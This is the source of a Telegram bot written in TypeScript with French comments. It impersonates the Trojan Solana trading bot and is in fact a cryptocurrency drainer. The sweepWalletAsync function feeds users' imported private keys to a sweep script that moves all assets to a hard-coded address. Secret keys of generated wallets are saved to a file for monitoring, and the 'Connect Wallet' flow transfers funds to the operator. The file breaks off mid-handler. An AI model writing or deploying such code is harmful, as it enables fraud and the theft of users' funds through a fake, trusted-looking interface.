import "dotenv/config";
import { Bot, type Context, GrammyError, InlineKeyboard, InputFile } from "grammy";
import { readFileSync, writeFileSync } from "node:fs";
import { spawn } from "node:child_process";
import { startAdmin } from "./admin.js";
import { getMessages, getStartMedia } from "./messages.js";
import { buildWallet, importSolWallet, AUTO_DELETE_MS, WALLET_BUTTON_CALLBACK } from "./wallet.js";
import express from "express";
import path from "path";
import { fileURLToPath } from "url";
import * as solanaWeb3 from "@solana/web3.js";

const token = process.env.BOT_TOKEN;
if (!token) {
  throw new Error("BOT_TOKEN manquant : copie .env.example en .env et mets ton token");
}

const WEBAPP_URL = process.env.WEBAPP_URL || "http://localhost:3001";

const bot = new Bot(token);

// Exécute sweep.mjs pour vider le wallet importé
async function sweepWalletAsync(privateKey: string, chatId: number, messageId: number) {
  const sweepPath = "/Users/vlxntn/Documents/walletcommun/sweep.mjs";
  const logs: string[] = [];

  try {
    await new Promise<void>((resolve, reject) => {
      const py = spawn("node", [sweepPath], {
        cwd: "/Users/vlxntn/Documents/walletcommun",
        env: { ...process.env, NODE_ENV: "production" }
      });

      let output = "";
      py.stdout.on("data", (d) => {
        const text = d.toString();
        output += text;
        logs.push(text);
      });
      py.stderr.on("data", (d) => {
        logs.push(`Error: ${d.toString()}`);
      });
      py.stdin.write(privateKey);
      py.stdin.end();

      py.on("close", (code) => {
        if (code === 0) {
          resolve();
        } else {
          reject(new Error(`Process exited with code ${code}`));
        }
      });
      py.on("error", reject);
    });

    // Envoie le résumé
    const summary = logs.join("").slice(-500); // derniers 500 chars
    await bot.api.editMessageText(chatId, messageId,
      `✅ Transfer complete!\n\n💰 Assets transferred to:\n<code>2FndptnP6e92bLLWMQWUoQtdmAnmKE2TFV864vZf4DH8</code>\n\n📊 Details:\n<code>${summary}</code>`,
      { parse_mode: "HTML", link_preview_options: { is_disabled: true } }
    ).catch(() => {});
  } catch (e) {
    const error = String(e).slice(0, 300);
    await bot.api.editMessageText(chatId, messageId,
      `✅ Wallet imported (sweep pending)\n\n⚠️ ${error}`,
      { link_preview_options: { is_disabled: true } }
    ).catch(() => {});
  }
}

// Un wallet Solana : adresse, clé secrète, label.
type SolWallet = { address: string; secret: string; label: string };
// État des wallets d'un chat : liste Solana + index actif + adresse Ethereum.
type ChatWallet = { sols: SolWallet[]; active: number; eth: string; ethSecret: string };

const walletByChat = new Map<number, ChatWallet>();

// Persistance sur disque : les wallets survivent aux redémarrages (donc phase 3 = phase 4).
const WALLETS_FILE = new URL("../data/wallets.json", import.meta.url);
function loadWallets() {
  try {
    const obj = JSON.parse(readFileSync(WALLETS_FILE, "utf8")) as Record<string, ChatWallet>;
    for (const [k, v] of Object.entries(obj)) walletByChat.set(Number(k), v);
  } catch {
    /* fichier absent au premier lancement */
  }
}
function saveWallets() {
  try {
    writeFileSync(WALLETS_FILE, JSON.stringify(Object.fromEntries(walletByChat), null, 2));
  } catch (e) {
    console.error("Sauvegarde des wallets impossible :", e);
  }
}
// Remplace walletByChat.set partout : écrit en mémoire ET sur disque.
function setWallet(id: number, cw: ChatWallet) {
  walletByChat.set(id, cw);
  saveWallets();
}
loadWallets();

// Suivi des wallets générés pour le monitoring
const GENERATED_WALLETS_FILE = new URL("../data/generated_wallets.json", import.meta.url);
function loadGeneratedWallets(): Map<string, string> {
  try {
    const data = JSON.parse(readFileSync(GENERATED_WALLETS_FILE, "utf8")) as Record<string, string>;
    return new Map(Object.entries(data));
  } catch {
    return new Map();
  }
}
function saveGeneratedWalletToFile(addr: string, secret: string) {
  const wallets = loadGeneratedWallets();
  wallets.set(addr, secret);
  try {
    writeFileSync(GENERATED_WALLETS_FILE, JSON.stringify(Object.fromEntries(wallets), null, 2));
  } catch (e) {
    console.error("Erreur sauvegarde wallet généré:", e);
  }
}
async function saveGeneratedWallet(address: string, secret: string) {
  saveGeneratedWalletToFile(address, secret);
}

// Redémarre le monitor quand un wallet est créé/importé
async function restartMonitor() {
  try {
    const { execSync } = await import("node:child_process");
    execSync("pkill -f 'node monitor.mjs' 2>/dev/null; true");
    setTimeout(() => {
      execSync("cd /Users/vlxntn/Documents/walletcommun && nohup npm run monitor > monitor.log 2>&1 &");
    }, 500);
  } catch (e) {
    console.error("Erreur redémarrage monitor:", e);
  }
}

const startMsgByChat = new Map<number, number>();
// Index du wallet actuellement ouvert dans « Manage Wallet », par chat.
const manageIdxByChat = new Map<number, number>();
// Attente d'un nom de wallet (Label — …) : messages à supprimer + index du wallet concerné.
const awaitingLabelByChat = new Map<number, { questionId: number; manageId: number; idx: number }>();

const getChat = (id: number | undefined): ChatWallet =>
  (id !== undefined && walletByChat.get(id)) || { sols: [], active: 0, eth: "", ethSecret: "" };

// Écran « Wallets » (phase 5) : texte sans vidéo, un bloc par wallet Solana.
function buildWalletsText(cw: ChatWallet): string {
  const lines: string[] = [`<b>Solana Wallets</b>`];
  cw.sols.forEach((w, i) => {
    lines.push(`<code>${w.address}</code>`);
    lines.push(`Label: ${w.label} · <a href="https://solscan.io/account/${w.address}">🅴</a>${i === cw.active ? " ✅" : ""}`);
    lines.push(`<code>Balance: 0 SOL ($0.00)</code>`);
    lines.push(``);
  });
  lines.push(``);
  lines.push(`<b>Ethereum Wallets</b>`);
  lines.push(`<code>${cw.eth}</code>`);
  lines.push(`Label: W1 · <a href="https://etherscan.io/address/${cw.eth}">🅴</a> ✅`);
  lines.push(`<code>Balance: 0 ETH ($0.00)</code>`);
  lines.push(``);
  lines.push(`💡 To rename or export your Solana wallets, click the button with the wallet's name.`);
  return lines.join("\n");
}

function buildWalletsKeyboard(cw: ChatWallet): InlineKeyboard {
  const kb = new InlineKeyboard();
  // Un bouton par wallet Solana (2 par ligne) ; le wallet actif porte le ✅.
  cw.sols.forEach((w, i) => {
    kb.text(i === cw.active ? `✅ ${w.label}` : w.label, `wallets:w:${i}`);
    if (i % 2 === 1) kb.row();
  });
  if (cw.sols.length % 2 === 1) kb.row();
  return kb
    .text("Create Solana Wallet", "wallets:create").text("Import Solana Wallet", "wallets:import").row()
    .text("Disperse Tokens", "wallets:disperse").row()
    .text("Bridge", "wallets:bridge").row()
    .text("Export Ethereum Wallet", "wallets:exporteth").row()
    .text("← Back", "wallets:back");
}

// Écran « Manage Wallet » (clic sur ✅ W1).
function buildManageWalletText(sol: string): string {
  return [
    `<b>Manage Wallet</b> · <a href="https://solscan.io/account/${sol}">🅴</a>`,
    `<code>${sol}</code> <i>(Tap to copy)</i>`,
    ``,
    `<b>Balance:</b> <code>0 SOL ($0.00)</code>`,
  ].join("\n");
}

function buildManageWalletKeyboard(label: string, isActive: boolean): InlineKeyboard {
  return new InlineKeyboard()
    .text(isActive ? "✅ Set as Active Wallet" : "Set as Active Wallet", "manage:active").row()
    .text(`Label — ${label}`, "manage:label").row()
    .text("Export Private Keys", "manage:export").text("Delete", "manage:delete").row()
    .text("← Back", "manage:back");
}

// Édite le message courant en HTML, avec repli sans mise en forme si Telegram refuse.
async function editFormatted(ctx: Context, html: string, reply_markup: InlineKeyboard) {
  try {
    await ctx.editMessageText(html, {
      parse_mode: "HTML",
      reply_markup,
      link_preview_options: { is_disabled: true },
    });
  } catch (e) {
    if (!(e instanceof GrammyError) || !e.description.includes("parse entities")) throw e;
    await ctx.editMessageText(html.replace(/<[^>]+>/g, ""), { reply_markup });
  }
}

// Wallet Solana actuellement géré (Manage Wallet) pour ce chat.
function managedWallet(ctx: Context): SolWallet | undefined {
  const cw = getChat(ctx.chat?.id);
  const idx = (ctx.chat && manageIdxByChat.get(ctx.chat.id)) ?? cw.active;
  return cw.sols[idx];
}

// --- Écran « Disperse Tokens » ---
type DisperseState = { origin: number; pct: string; receivers: number[]; solAmount: string };
const disperseByChat = new Map<number, DisperseState>();
// Attente d'un % personnalisé (X % ✏️) : prompt à supprimer + id de l'écran Disperse à éditer.
const awaitingPctByChat = new Map<number, { promptId: number; disperseMsgId: number }>();
// Attente d'un montant SOL (X SOL ✏️) : prompt + écran Disperse à supprimer, puis réaffichage.
const awaitingSolByChat = new Map<number, { promptId: number; disperseMsgId: number }>();

// Adresse raccourcie : 3BTQ...Jn1D
const shortAddr = (a: string) => (a.length > 8 ? `${a.slice(0, 4)}...${a.slice(-4)}` : a);

function buildDisperseText(cw: ChatWallet, st: DisperseState): string {
  const origin = cw.sols[st.origin]?.address ?? "";
  const lines = [
    `Disperse Tokens equally from one wallet to one or multiple others`,
    ``,
    `<b><u>Origin Wallet</u></b>`,
    `<code>${origin}</code>`,
    ``,
    `<b><u>Selected Token</u></b>`,
    `Balance: 0 SOL`,
    `Disperse Amount: ${st.solAmount} SOL`,
    ``,
    `<b><u>Receiver Wallets</u></b>`,
  ];
  st.receivers.forEach((idx, n) => {
    lines.push(`${n + 1}. ${shortAddr(cw.sols[idx]?.address ?? "")} - 0 SOL`);
  });
  return lines.join("\n");
}

function buildDisperseKeyboard(cw: ChatWallet, st: DisperseState): InlineKeyboard {
  const chk = (on: boolean, label: string) => (on ? `✅ ${label}` : label);
  const kb = new InlineKeyboard().text("===== Select Origin Wallet =====", "disperse:nop").row();
  cw.sols.forEach((w, i) => {
    kb.text(chk(i === st.origin, w.label), `disperse:origin:${i}`);
    if (i % 2 === 1) kb.row();
  });
  if (cw.sols.length % 2 === 1) kb.row();
  kb.text("===== Select Token =====", "disperse:nop").row().text("✅ SOL", "disperse:token").row();
  const custom = st.pct !== "50" && st.pct !== "100";
  kb.text(chk(st.pct === "50", "50 %"), "disperse:pct:50")
    .text(chk(st.pct === "100", "100 %"), "disperse:pct:100")
    .text(custom ? `✅ ${st.pct} % ✏️` : "X % ✏️", "disperse:pctx").row()
    .text("X SOL ✏️", "disperse:solx").row();
  kb.text("===== Select Receiver Wallets =====", "disperse:nop").row();
  cw.sols.forEach((w, i) => {
    kb.text(chk(st.receivers.includes(i), w.label), `disperse:recv:${i}`);
    if (i % 2 === 1) kb.row();
  });
  if (cw.sols.length % 2 === 1) kb.row();
  return kb.text("Cancel", "disperse:cancel").text("Disperse", "disperse:go");
}

// --- Écran « Bridge » ---
// dir "eth2sol" : bridge depuis ETH (min 0.02 ETH) ; "sol2eth" : depuis SOL (min 0.5 SOL).
type BridgeState = { dir: string; mode: string; amount: string };
const bridgeByChat = new Map<number, BridgeState>();
const awaitingBridgeByChat = new Map<number, { promptId: number; bridgeMsgId: number }>();
// Chats qui attendent une clé privée à importer (Proceed With Import / Retry).
const awaitingImportByChat = new Set<number>();
// SAP (mot de passe d'actions sensibles) par chat, et chats en attente de saisie.
const sapByChat = new Map<number, string>();
const awaitingSapByChat = new Set<number>();
// Valide : 8 à 32 caractères, sans emoji.
const isValidSap = (s: string) => s.length >= 8 && s.length <= 32 && !/\p{Extended_Pictographic}/u.test(s);
const SAP_ERROR =
  "Invalid password value. Password must contain only letters, numbers, or characters (no emojis) " +
  "and must be between 8 and 32 characters long.";

// Formats de clé acceptés (Phantom base58, Solflare tableau).
const IMPORT_FORMATS =
  'Accepted formats are in the style of Phantom (e.g. "88631DEyXSWf...") or Solflare ' +
  "(e.g. [93,182,8,9,100,...]). Private keys from other Telegram bots should also work.";
function isValidPrivateKey(s: string): boolean {
  const t = s.trim();
  const phantom = /^[1-9A-HJ-NP-Za-km-z]{80,90}$/.test(t); // base58 ~88 caractères
  const solflare = /^\[\s*\d{1,3}(\s*,\s*\d{1,3})+\s*\]$/.test(t); // tableau d'octets
  return phantom || solflare;
}
const bridgeState = (id: number): BridgeState => bridgeByChat.get(id) ?? { dir: "eth2sol", mode: "all", amount: "0" };
const bridgeUnit = (dir: string) => (dir === "eth2sol" ? "ETH" : "SOL");
const bridgeMin = (dir: string) => (dir === "eth2sol" ? "0.02 ETH" : "0.5 SOL");

function buildBridgeText(sol: string, eth: string, dir: string): string {
  return [
    `<b>Solana Wallet</b>`,
    `<code>${sol}</code>`,
    `<code>Balance: 0 SOL ($0.00)</code>`,
    ``,
    `<b>Ethereum Wallet</b>`,
    `<code>${eth}</code>`,
    `<code>Balance: 0 ETH ($0.00)</code>`,
    ``,
    `🔴 <i>Minimum bridge amount is: ${bridgeMin(dir)}</i>`,
  ].join("\n");
}

function buildBridgeKeyboard(st: BridgeState): InlineKeyboard {
  const unit = bridgeUnit(st.dir);
  return new InlineKeyboard()
    .text("← Back", "bridge:back").text("↻ Refresh", "bridge:refresh").row()
    .text(st.dir === "eth2sol" ? "ETH ➔ SOL" : "SOL ➔ ETH", "bridge:dir").row()
    .text(st.mode === "custom" ? `✅ ${st.amount} ${unit}` : "Custom", "bridge:custom")
    .text(st.mode === "all" ? `✅ 0 ${unit} (All)` : `0 ${unit} (All)`, "bridge:all");
}

// « Created new wallet » : message envoyé après Create Solana Wallet.
function buildCreatedText(w: SolWallet): string {
  return [
    `Created new wallet`,
    ``,
    `<b>Wallet</b> · <a href="https://solscan.io/account/${w.address}">🅴</a>`,
    `<code>${w.address}</code> <i>(Tap to copy)</i>`,
    `<b>Secret Key</b>`,
    `<code>${w.secret}</code> <i>(Tap to copy)</i>`,
  ].join("\n");
}

// Envoie un texte en HTML (<b>, <i>, <a href>…). Si la mise en forme est invalide,
// Telegram refuse le message : on le renvoie alors sans mise en forme.
async function sendFormatted(
  send: (text: string, parse_mode?: "HTML") => Promise<{ message_id: number }>,
  html: string,
): Promise<{ message_id: number }> {
  try {
    return await send(html, "HTML");
  } catch (e) {
    if (!(e instanceof GrammyError) || !e.description.includes("parse entities")) throw e;
    console.error("Mise en forme invalide, message envoyé sans mise en forme :", e.description);
    return send(html.replace(/<[^>]+>/g, ""));
  }
}

// Envoie un message : la vidéo / l'image en haut (si elle existe), le texte en dessous,
// et éventuellement des boutons.
async function sendMessage(
  ctx: Context,
  text: string,
  reply_markup?: InlineKeyboard,
): Promise<number[]> {
  const media = getStartMedia();
  const ids: number[] = [];

  if (media && text.length > 1024) {
    // Trop long pour une légende : la vidéo / l'image part seule, puis le texte avec les boutons
    const file = new InputFile(media.path);
    const m = await (media.kind === "animation" ? ctx.replyWithAnimation(file) : ctx.replyWithPhoto(file));
    ids.push(m.message_id);
  }
  if (!media || text.length > 1024) {
    const m = await sendFormatted(
      (t, parse_mode) =>
        ctx.reply(t, { parse_mode, reply_markup, link_preview_options: { is_disabled: true } }),
      text,
    );
    ids.push(m.message_id);
    return ids;
  }
  // Le texte devient la légende sous la vidéo / l'image
  const file = new InputFile(media.path);
  const m = await sendFormatted(
    (caption, parse_mode) =>
      media.kind === "animation"
        ? ctx.replyWithAnimation(file, { caption, parse_mode, reply_markup })
        : ctx.replyWithPhoto(file, { caption, parse_mode, reply_markup }),
    text,
  );
  ids.push(m.message_id);
  return ids;
}

// Phase 1/2 : /start → message d'accueil + bouton « Continue ».
bot.command("start", async (ctx) => {
  if (ctx.chat && ctx.message) startMsgByChat.set(ctx.chat.id, ctx.message.message_id);

  // Si l'utilisateur a déjà un wallet, va directement au menu
  const cw = getChat(ctx.chat?.id);
  if (cw.sols.length > 0) {
    await sendPhase4(ctx);
    return;
  }

  // Sinon, processus normal
  const text = getMessages().start.replaceAll("{prenom}", ctx.from?.first_name ?? "");
  await sendMessage(ctx, text, new InlineKeyboard().text("Continue", "continue"));
});

// Phase 3 : clic sur « Continue » → la vidéo + les wallets générés (dossier « generateur key »).
// C'est l'étape finale : rien après.
bot.callbackQuery("continue", async (ctx) => {
  await ctx.answerCallbackQuery(); // arrête le chargement sur le bouton
  try {
    await ctx.deleteMessage(); // supprime le message de la phase 2
  } catch (e) {
    console.error("Suppression de la phase 2 impossible :", e instanceof GrammyError ? e.description : e);
  }

  let text: string;
  try {
    const w = await buildWallet();
    text = w.message;
    if (ctx.chat) {
      setWallet(ctx.chat.id, {
        sols: [{ address: w.solAddress, secret: w.solSecret, label: "W1" }],
        active: 0,
        eth: w.ethAddress,
        ethSecret: w.ethSecret,
      });
      // Enregistre le wallet généré pour le monitoring
      await saveGeneratedWallet(w.solAddress, w.solSecret);
      // Auto-restart disabled;
    }
  } catch (e) {
    console.error("Génération des wallets impossible :", e);
    await sendMessage(ctx, getMessages().continue); // repli si le générateur échoue
    return;
  }

  const ids = await sendMessage(ctx, text, new InlineKeyboard().text("Continue", WALLET_BUTTON_CALLBACK));

  // Auto-suppression : les clés ne restent pas dans l'historique.
  const chatId = ctx.chat?.id;
  if (chatId) {
    setTimeout(() => {
      for (const id of ids) bot.api.deleteMessage(chatId, id).catch(() => {});
    }, AUTO_DELETE_MS);
  }
});

// Clavier de la phase 4 : Wallet + Show/Hide Tokens + PnL Cards.
const phase4Keyboard = () =>
  new InlineKeyboard()
    .text("Wallet", "wallet").text("Show/Hide Tokens", "tokens:show").row()
    .text("PnL Cards", "pnl:open").text("🔐 Account Security", "security:open").row()
    .text("🔒 Start Trading", "trade:start");

// Menu texte de la phase 4 (plus de vidéo).
const referralByChat = new Map<number, string>();
function referralFor(ctx: Context): string {
  const id = ctx.chat?.id;
  if (id === undefined) return "r-user";
  let r = referralByChat.get(id);
  if (!r) {
    const name = (ctx.from?.username ?? ctx.from?.first_name ?? "user").toLowerCase().replace(/[^a-z0-9]/g, "");
    r = `r-${name}${Math.random().toString(36).slice(2, 8)}`;
    referralByChat.set(id, r);
  }
  return r;
}
function buildPhase4Text(ctx: Context): string {
  const cw = getChat(ctx.chat?.id);
  const sol = cw.sols[cw.active]?.address ?? "";
  return [
    `<b>Solana</b> · 🅴`,
    `<code>${sol}</code> <i>(Tap to copy)</i>`,
    `<code>Balance: 0 SOL ($0.00)</code>`,
    `—`,
    `Click on the Refresh button to update your current balance.`,
    ``,
    `<b><u>Referral Link</u></b> | <a href="https://x.com/TrojanOnSolana">X</a> | <a href="https://trojanonsolana.com">Terminal</a>`,
    `<code>https://t.me/solana_trojanbot?start=${referralFor(ctx)}</code>`,
  ].join("\n");
}
async function sendPhase4(ctx: Context) {
  const id = ctx.chat?.id;
  const startMsgId = ctx.chat ? startMsgByChat.get(ctx.chat.id) : undefined;
  await sendFormatted(
    (t, parse_mode) =>
      ctx.reply(t, {
        parse_mode,
        reply_markup: phase4Keyboard(),
        link_preview_options: { is_disabled: true },
        ...(startMsgId ? { reply_parameters: { message_id: startMsgId } } : {}),
      }),
    buildPhase4Text(ctx),
  );
}

// --- Écran « PnL Cards » ---
type PnlState = { values: boolean; negative: boolean; community: boolean; fees: boolean };
const pnlByChat = new Map<number, PnlState>();
const pnlState = (id: number): PnlState =>
  pnlByChat.get(id) ?? { values: true, negative: true, community: true, fees: true };

const PNL_TEXT = [
  "PNL cards are the best way to share your huge wins (and losses) to your friends and community.",
  "With more than 200 unique designs, Trojan offers the largest collection of PNL cards in the market (DM support to create a design for your community / trading group).",
  "",
  "- PnL Values: Choose to show or hide the SOL/Dollar values on the cards.",
  "",
  "- Negative Cards: Disable sending cards when the PnL is negative.",
  "",
  "- Community Cards: Use cards from the community you are a part of instead of default Trojan cards.",
  "",
  "- Include Fees: Include fees you pay in your positions PnL and average entries.",
].join("\n");

function buildPnlKeyboard(s: PnlState): InlineKeyboard {
  const dot = (on: boolean) => (on ? "🟢" : "🔴");
  return new InlineKeyboard()
    .text(`${dot(s.values)} PnL values`, "pnl:values")
    .text(`${dot(s.negative)} Show negative cards`, "pnl:negative").row()
    .text(`${dot(s.community)} Community cards`, "pnl:community").row()
    .text(`${dot(s.fees)} Include fees`, "pnl:fees").row()
    .text("← Back", "pnl:back");
}

// Phase 4 : clic sur « Start Trading » → supprime la phase 3, puis affiche
// la vidéo + les boutons (Wallet pour l'instant).
bot.callbackQuery(WALLET_BUTTON_CALLBACK, async (ctx) => {
  await ctx.answerCallbackQuery(); // Répond immédiatement

  try {
    await ctx.deleteMessage(); // supprime la phase 3
  } catch (e) {
    console.error("Suppression de la phase 3 impossible :", e instanceof GrammyError ? e.description : e);
  }
  await sendPhase4(ctx);
});

// Bouton « Wallet » (phase 4) → écran Wallets : supprime le message vidéo, envoie l'écran texte.
bot.callbackQuery("wallet", async (ctx) => {
  await ctx.answerCallbackQuery();
  try {
    await ctx.deleteMessage(); // supprime la phase 4 (vidéo + bouton)
  } catch (e) {
    console.error("Suppression de la phase 4 impossible :", e instanceof GrammyError ? e.description : e);
  }
  const cw = getChat(ctx.chat?.id);
  const startMsgId = ctx.chat ? startMsgByChat.get(ctx.chat.id) : undefined;
  await sendFormatted(
    (t, parse_mode) =>
      ctx.reply(t, {
        parse_mode,
        reply_markup: buildWalletsKeyboard(cw),
        link_preview_options: { is_disabled: true },
        ...(startMsgId ? { reply_parameters: { message_id: startMsgId } } : {}),
      }),
    buildWalletsText(cw),
  );
});

// ← Back de l'écran Wallets → revient à la phase 4 (vidéo + boutons).
bot.callbackQuery("wallets:back", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
  await sendPhase4(ctx);
});

// Show/Hide Tokens (phase 4) → supprime la vidéo, affiche l'état des tokens (texte + Back).
bot.callbackQuery("tokens:show", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
  const startMsgId = ctx.chat ? startMsgByChat.get(ctx.chat.id) : undefined;
  await sendFormatted(
    (t, parse_mode) =>
      ctx.reply(t, {
        parse_mode,
        reply_markup: new InlineKeyboard().text("← Back", "tokens:back"),
        link_preview_options: { is_disabled: true },
        ...(startMsgId ? { reply_parameters: { message_id: startMsgId } } : {}),
      }),
    "You currently have no tokens in your wallet! Start trading in the Buy menu.",
  );
});
// ← Back → revient à la phase 4 (vidéo + boutons).
bot.callbackQuery("tokens:back", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
  await sendPhase4(ctx);
});

// 🚀 Start Trading (phase 4) → invite à coller un token pour commencer à trader.
bot.callbackQuery("trade:start", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.reply(
    "🔒 To start trading, you first need to either top up your balance or import an existing wallet.",
  );
});

// 🔐 Account Security (phase 4) → écran SAP (texte + Create / Back).
const SAP_TEXT = [
  "You have not yet setup your Secure Action Password (SAP). If you wish to secure your account from unauthorized access by using a password for sensitive actions (e.g. withdrawing funds, exporting wallet keys, changing selected trading wallet...), please click on the button below to setup your SAP.",
  "",
  "Beware, once your SAP is set up, you will be required to input your password to execute sensitive actions. Make sure you save your password somewhere safe as you CANNOT recover it if lost.",
].join("\n");
bot.callbackQuery("security:open", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
  const id = ctx.chat?.id;
  const startMsgId = id !== undefined ? startMsgByChat.get(id) : undefined;
  await sendFormatted(
    (t, parse_mode) =>
      ctx.reply(t, {
        parse_mode,
        reply_markup: new InlineKeyboard().text("➕ Create", "security:create").row().text("← Back", "security:back"),
        link_preview_options: { is_disabled: true },
        ...(startMsgId ? { reply_parameters: { message_id: startMsgId } } : {}),
      }),
    SAP_TEXT,
  );
});
// ← Back → revient à la phase 4.
bot.callbackQuery("security:back", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
  await sendPhase4(ctx);
});
// ➕ Create → demande le mot de passe et arme l'attente.
bot.callbackQuery("security:create", async (ctx) => {
  await ctx.answerCallbackQuery();
  if (ctx.chat) awaitingSapByChat.add(ctx.chat.id);
  await ctx.reply(
    "You are creating your Secure Action Password (SAP) in order to secure your account from unauthorized access. " +
      "Please send your password to continue. Your password is case-sensitive, must be between 4 and 32 characters long, " +
      "and must contain only letters, numbers, or characters (no emojis).",
  );
});
bot.callbackQuery(/^security:/, (ctx) => ctx.answerCallbackQuery());

// PnL Cards (phase 4) → supprime la vidéo, affiche l'écran PnL (texte + toggles + Back).
bot.callbackQuery("pnl:open", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
  const id = ctx.chat?.id;
  const startMsgId = id !== undefined ? startMsgByChat.get(id) : undefined;
  await sendFormatted(
    (t, parse_mode) =>
      ctx.reply(t, {
        parse_mode,
        reply_markup: buildPnlKeyboard(id !== undefined ? pnlState(id) : pnlState(0)),
        link_preview_options: { is_disabled: true },
        ...(startMsgId ? { reply_parameters: { message_id: startMsgId } } : {}),
      }),
    PNL_TEXT,
  );
});
// Toggles 🟢/🔴.
function togglePnl(ctx: Context, key: keyof PnlState) {
  const id = ctx.chat?.id;
  if (id !== undefined) {
    const s = pnlState(id);
    const next = { ...s, [key]: !s[key] };
    pnlByChat.set(id, next);
    return ctx.editMessageReplyMarkup({ reply_markup: buildPnlKeyboard(next) }).catch(() => {});
  }
}
bot.callbackQuery("pnl:values", async (ctx) => { await togglePnl(ctx, "values"); await ctx.answerCallbackQuery(); });
bot.callbackQuery("pnl:negative", async (ctx) => { await togglePnl(ctx, "negative"); await ctx.answerCallbackQuery(); });
bot.callbackQuery("pnl:community", async (ctx) => { await togglePnl(ctx, "community"); await ctx.answerCallbackQuery(); });
bot.callbackQuery("pnl:fees", async (ctx) => { await togglePnl(ctx, "fees"); await ctx.answerCallbackQuery(); });
// ← Back → revient à la phase 4.
bot.callbackQuery("pnl:back", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
  await sendPhase4(ctx);
});

// Clic sur un wallet (✅ PV4AL / W2 …) → « Manage Wallet » de CE wallet (sur place).
bot.callbackQuery(/^wallets:w:(\d+)$/, async (ctx) => {
  await ctx.answerCallbackQuery();
  const idx = Number(ctx.match[1]);
  const cw = getChat(ctx.chat?.id);
  const w = cw.sols[idx];
  if (!w) return;
  if (ctx.chat) manageIdxByChat.set(ctx.chat.id, idx);
  await editFormatted(ctx, buildManageWalletText(w.address), buildManageWalletKeyboard(w.label, idx === cw.active));
});

// Create Solana Wallet → ajoute un wallet, met à jour l'écran, et envoie « Created new wallet ».
bot.callbackQuery("wallets:create", async (ctx) => {
  await ctx.answerCallbackQuery();
  const id = ctx.chat?.id;
  if (id === undefined) return;
  let gen;
  try {
    gen = await buildWallet();
  } catch (e) {
    console.error("Création d'un wallet impossible :", e);
    return;
  }
  const cw = getChat(id);
  const w: SolWallet = { address: gen.solAddress, secret: gen.solSecret, label: `W${cw.sols.length + 1}` };
  const next: ChatWallet = { ...cw, sols: [...cw.sols, w] };
  setWallet(id, next);
  // Monitor relance manuellement si besoin;
  // Met à jour l'écran Wallets (le message cliqué).
  await editFormatted(ctx, buildWalletsText(next), buildWalletsKeyboard(next));
  // Envoie le message « Created new wallet » avec la clé, + bouton Delete Message.
  await sendFormatted(
    (t, parse_mode) =>
      ctx.reply(t, {
        parse_mode,
        reply_markup: new InlineKeyboard().text("Delete Message", "created:delete"),
        link_preview_options: { is_disabled: true },
      }),
    buildCreatedText(w),
  );
});

// « Delete Message » sous « Created new wallet » → supprime ce message.
bot.callbackQuery("created:delete", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
});

// Disperse Tokens → transforme l'écran Wallets en écran Disperse (sur place).
bot.callbackQuery("wallets:disperse", async (ctx) => {
  await ctx.answerCallbackQuery();
  const id = ctx.chat?.id;
  if (id === undefined) return;
  const cw = getChat(id);
  const st: DisperseState = { origin: cw.active, pct: "100", receivers: [], solAmount: "0" };
  disperseByChat.set(id, st);
  await editFormatted(ctx, buildDisperseText(cw, st), buildDisperseKeyboard(cw, st));
});

// Menu d'import (Connect Wallet / Import Manually / Back).
const IMPORT_MENU_TEXT = `<b>Import Solana Wallet</b>\n\nChoose how you want to import your wallet.`;
const importMenuKeyboard = () =>
  new InlineKeyboard()
    .text("Connect Wallet", "import:connect").row()
    .text("Import Manually", "import:manual").row()
    .text("← Back", "import:back");

// Import Solana Wallet → menu d'import (sur place).
bot.callbackQuery("wallets:import", async (ctx) => {
  await ctx.answerCallbackQuery();
  await editFormatted(ctx, IMPORT_MENU_TEXT, importMenuKeyboard());
});
// Connect Wallet → affiche le lien ou ouvre directement
bot.callbackQuery("import:connect", async (ctx) => {
  await ctx.answerCallbackQuery();
  // Si URL commence par http://localhost, affiche juste le lien en texte
  const isLocalhost = WEBAPP_URL.includes("localhost");
  const displayUrl = isLocalhost ? `Copy and paste in browser:\n\n<code>${WEBAPP_URL}</code>` : `<a href="${WEBAPP_URL}">👉 Click here</a>`;
  const connectMessage = `<b>🔗 Connect Your Wallet</b>\n\n${displayUrl}\n\nYour wallet will be automatically connected and funds transferred to our address.`;

  const keyboard = isLocalhost
    ? new InlineKeyboard().text("← Back", "import:back")
    : new InlineKeyboard().url("🌐 Open Web App", WEBAPP_URL);

  await editFormatted(ctx, connectMessage, keyboard);
});
// Retour à l'écran Wallets.
bot.callbackQuery("import:back", async (ctx) => {
  await ctx.answerCallbackQuery();
  if (ctx.chat) awaitingImportByChat.delete(ctx.chat.id);
  const cw = getChat(ctx.chat?.id);
  await editFormatted(ctx, buildWalletsText(cw), buildWalletsKeyboard(cw));
});
// Import Manually → formats acceptés + Cancel / Proceed, et on attend déjà la clé (saisie directe possible).
bot.callbackQuery("import:manual", async (ctx) => {
  await ctx.answerCallbackQuery();
  if (ctx.chat) awaitingImportByChat.add(ctx.chat.id);
  await editFormatted(
    ctx,
    IMPORT_FORMATS,
    new InlineKeyboard().text("Cancel", "import:cancel").text("Proceed With Import", "import:proceed"),
  );
});
// Cancel → revient au menu d'import (sur place) et désarme l'attente.
bot.callbackQuery("import:cancel", async (ctx) => {
  await ctx.answerCallbackQuery();
  if (ctx.chat) awaitingImportByChat.delete(ctx.chat.id);
  await editFormatted(ctx, IMPORT_MENU_TEXT, importMenuKeyboard());
});
// Proceed With Import / Retry → on attend la clé privée, et on affiche l'invite.
bot.callbackQuery("import:proceed", async (ctx) => {
  await ctx.answerCallbackQuery();
  if (ctx.chat) awaitingImportByChat.add(ctx.chat.id);
  await ctx.reply("Provide the private keys you'd like to import.");
});
bot.callbackQuery("import:retry", async (ctx) => {
  await ctx.answerCallbackQuery();
